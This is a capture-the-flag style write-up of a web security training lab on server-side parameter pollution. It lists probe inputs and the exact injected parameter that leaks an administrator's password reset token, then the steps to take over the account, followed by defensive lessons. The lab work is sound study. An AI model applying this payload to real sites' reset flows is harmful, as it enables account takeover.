# Lab: Exploiting server-side parameter pollution in a query string

- **Lab Name:** Exploiting server-side parameter pollution in a query string
- **Vulnerability Type:** API Testing — server-side parameter pollution (SSP) in a query string
- **Difficulty:** Practitioner
- **Status:** SOLVED 28 Nov 2026 (banner verified)
- **Instance:** https://0ac6004904017c49802544860080003f.web-security-academy.net/
- **Endpoint:** `POST /forgot-password` → internal API `GET /api/users/{username}?field={field}`

## Solution

1. Trigger a password reset for `administrator`. The browser sends `POST /forgot-password` (form-urlencoded, `username` + `csrf` from the page).
2. The server places the `username` value into a server-side request's query string without escaping. Probe it:
   - `username=administratorx` → `Invalid username`
   - `username=administrator%26x=y` → `Parameter is not supported` (the `&` started a new server-side parameter)
   - `username=administrator%23` → `Field not specified` (the `#` truncated the query string, removing a `field` parameter)
   - `username=administrator%26field=x%23` → `Invalid field` (the injected `field` parameter is recognised)
3. The valid `field` values are `username` and `email` (both return 200). The reset-token field is `reset_token`:
   ```
   POST /forgot-password
   Content-Type: application/x-www-form-urlencoded
   username=administrator%26field=reset_token%23&csrf=<page csrf token>
   ```
   Response: `{"result":"mzgk0uywzbb7q01g171hr92pwwj3ls1x","type":"reset_token"}` — the administrator's password reset token is returned directly.
4. Open the reset page with the token: `GET /forgot-password?reset_token=<token>` and submit the form (csrf + `reset_token` field + `new-password-1` / `new-password-2`). **Note:** the form's hidden `reset_token` field is empty in the HTML — it must be filled from the action URL's query string, otherwise the server answers `400 "Invalid token"`. Also the `POST /forgot-password` itself needs the page's `csrf` token, otherwise `400 "Missing parameter 'csrf'"`.
5. Log in as `administrator` with the new password, open `/admin` and delete carlos (`GET /admin/delete?username=carlos`) — banner verified.

## Practical Explanation

The forgot-password handler builds an internal API URL by concatenating user input into a query string. A `&` in the input starts a new parameter on the server-side request, and a `#` truncates everything after it — so the attacker can add any parameter the internal API understands. The internal user API supports a `field` parameter, and one of its fields is the password reset token, which the API happily returns. From there it is a normal password reset: set a new password, log in as administrator, delete carlos.

## Lessons Learned

- Never build a server-side URL by concatenating raw user input. URL-encode every value, and build query strings from a parameter map, not string templates.
- An internal API must not expose sensitive fields (`reset_token`) to a caller that only asked for a username lookup — field-level authorization matters, not just endpoint-level.
- The `#` truncation trick is the query-string twin of path traversal: both come from putting user input into a URL without encoding.
- Debugging note: this lab's forgot-password POST returns `400 "Missing parameter 'csrf'"` without the page's csrf token, and the reset form's hidden token field must be filled from the action URL — the empty HTML value is not enough.
